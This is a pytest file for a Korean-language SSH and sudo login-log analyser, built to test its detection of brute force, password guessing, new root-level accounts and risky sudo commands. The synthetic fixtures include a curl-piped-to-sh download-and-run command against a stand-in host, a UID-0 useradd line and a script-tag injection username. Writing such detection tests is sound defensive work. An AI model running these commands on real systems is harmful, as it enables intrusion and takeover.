import io
import time

from test_pcap_auto import client, send  # noqa: F401

from lab.any_tool import tool_for_file, tool_for_text
from lab.login_log import as_text, is_login_log, look_logins, sample_login_log


def row(said, at="Dec 28 09:00:00", app="sshd[7]"):
    return f"{at} web1 {app}: {said}"


def fails(n, ip="203.0.113.9", who="root", start=100):
    return [row(f"Failed password for {who} from {ip} port 4000 ssh2", f"Dec 28 09:00:{i % 60:02d}", f"sshd[{start + i}]") for i in range(n)]


def titles(rows):
    return {f.title: f for f in look_logins("\n".join(rows)).findings}


def test_sample_story():
    looked = look_logins(sample_login_log())
    found = {f.title: f for f in looked.findings}
    assert found["비밀번호를 맞힌 것으로 보임"].actor == "203.0.113.50" and "24번" in found["비밀번호를 맞힌 것으로 보임"].evidence[0]
    assert found["새 계정이 생김"].severity == found["관리자 권한을 줌"].severity == found["기록을 지움"].severity == "높음"
    assert "거절된 sudo" not in found and "비밀번호 없이 들어오는 열쇠에 손댐" in found
    done = "\n".join(what for _at, what in looked.after)
    assert "backup2 로그인 (203.0.113.51" in done and "mina" not in done
    assert ("mina", "192.0.2.15", "publickey") in dict(looked.logins)
    assert "203.0.113.50" in looked.rules[-1][1] and "192.0.2.15" not in looked.rules[-1][1]


def test_counting():
    assert "비밀번호 대입" not in titles(fails(9)) and "비밀번호 대입" in titles(fails(10))
    again = row("message repeated 12 times: [ Failed password for root from 203.0.113.9 port 4000 ssh2]")
    assert "12번" in titles([again])["비밀번호 대입"].why
    # 같은 접속의 'Invalid user'와 'Failed password'는 한 번이다.
    pair = [row(t, app=f"sshd[{i}]") for i in range(6) for t in ("Invalid user bob from 203.0.113.9 port 1", "Failed password for invalid user bob from 203.0.113.9 port 1 ssh2",
                                                                    "Connection closed by invalid user bob 203.0.113.9 port 1 [preauth]")]
    assert look_logins("\n".join(pair)).attackers[0][1] == 6
    spread = [line for i in range(12) for line in fails(3, f"198.51.100.{i + 1}", start=i * 10)]
    assert set(titles(spread)) == {"여러 주소가 나눠서 하는 비밀번호 대입"}


def test_success():
    ok = row("Accepted password for root from 203.0.113.9 port 4000 ssh2", "Dec 28 09:01:00")
    assert "비밀번호를 맞힌 것으로 보임" in titles([*fails(5), ok]) and "비밀번호를 맞힌 것으로 보임" not in titles([*fails(4), ok])
    assert "root가 비밀번호로 로그인함" in titles([ok])
    key = row("Accepted publickey for root from 203.0.113.9 port 4000 ssh2: RSA SHA256:abc", "Dec 28 09:01:00")
    assert set(titles([*fails(12), key])) == {"비밀번호 대입"}


def test_attacker_chosen_names():
    # 아이디에 다른 주소를 적어도 줄 끝의 진짜 주소를 쓴다.
    looked = look_logins("\n".join(row("Failed password for invalid user root from 192.0.2.1 port 5 ssh2 from 203.0.113.9 port 4000 ssh2", app=f"sshd[{i}]") for i in range(12)))
    assert [a[0] for a in looked.attackers] == ["203.0.113.9"]
    typed = look_logins(row("Invalid user MyPass12! from 192.0.2.15 port 4000"))
    assert "MyPass12" not in as_text(typed) + str(typed.attackers)


def test_accounts_and_commands():
    found = titles([row("new user: name=x, UID=0, GID=0, home=/, shell=/bin/sh", app="useradd[1]"),
                    row("user kim added by root to group wheel", app="gpasswd[1]"), row("add 'web' to group 'www-data'", app="usermod[1]"),
                    row("  kim : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id", app="sudo"),
                    row("  lee : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql -pHunter22 -e x", app="sudo"),
                    row("  lee : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c curl http://a.test/x --password=Hunter22 | sh", app="sudo[3]")])
    assert set(found) == {"root와 같은 권한의 새 계정", "관리자 권한을 줌", "거절된 sudo", "인터넷에서 받은 스크립트를 바로 실행함"}
    assert found["거절된 sudo"].severity == "낮음" and "Hunter22" not in str(found)


def test_times():
    looked = look_logins("\n".join([*(r.replace("Dec 28 09:00", "Dec 31 23:59") for r in fails(12)),
                                    row("Accepted password for root from 203.0.113.9 port 1 ssh2", "Jan  1 00:00:30")]))
    assert "비밀번호를 맞힌 것으로 보임" in [f.title for f in looked.findings]
    iso = row("Failed password for root from 2001:db8::9 port 1 ssh2", "2026-12-28T09:00:00.123456+09:00", "sshd-session[9]")
    assert look_logins(iso).attackers[0][0] == "2001:db8::9" and is_login_log(iso)


def test_page(client):  # noqa: F811
    page = send(client, "/logs/login", sample="1").text
    assert "들어온 뒤에 한 일" in page and "PasswordAuthentication no" in page
    text = send(client, "/logs/login", text=sample_login_log(), format="txt")
    assert "attachment" in text.headers["Content-Disposition"] and "[높음]" in text.text
    assert "찾지 못했습니다" in send(client, "/logs/login", text="hello").text and "고르거나" in send(client, "/logs/login").text
    got = send(client, "/logs/login", file=(io.BytesIO(client.get("/logs/sample-auth.log").data), "auth.log"))
    assert "auth.log" in got.text
    assert "<script>" not in send(client, "/logs/login", text="\n".join(fails(12, who="<script>"))).text


def test_any_tool_and_large_input():
    assert tool_for_text(sample_login_log()) == tool_for_file("auth.log", sample_login_log().encode()) == "login_log"
    assert tool_for_text('192.0.2.1 - - [02/Mar/2026:09:01:00 +0900] "GET / HTTP/1.1" 200 1 "-" "x"') == "log_checker"
    began = time.perf_counter()
    look_logins("\n".join(fails(60) * 1000))
    for said in ("Failed password for " + "a from " * 600, "  a : " + " ; " * 1000, "Accepted " + " for " * 700):
        look_logins("\n".join([fails(1)[0], *[row(said, app=app) for app in ("sshd[1]", "sudo") for _ in range(50)]]))
    assert time.perf_counter() - began < 15


def test_odd_login():
    keys = [row(f"Accepted publickey for kim from 192.0.2.15 port {i} ssh2", f"Dec 2{i} 09:00:00") for i in range(3)]
    typed = "Accepted password for kim from {} port 9 ssh2"
    assert set(titles([*keys, row(typed.format("203.0.113.9"))])) == {"평소와 다른 로그인"}
    assert not titles([*keys, row(typed.format("192.0.2.15"))]) and not titles([*keys[:2], row(typed.format("203.0.113.9"))])
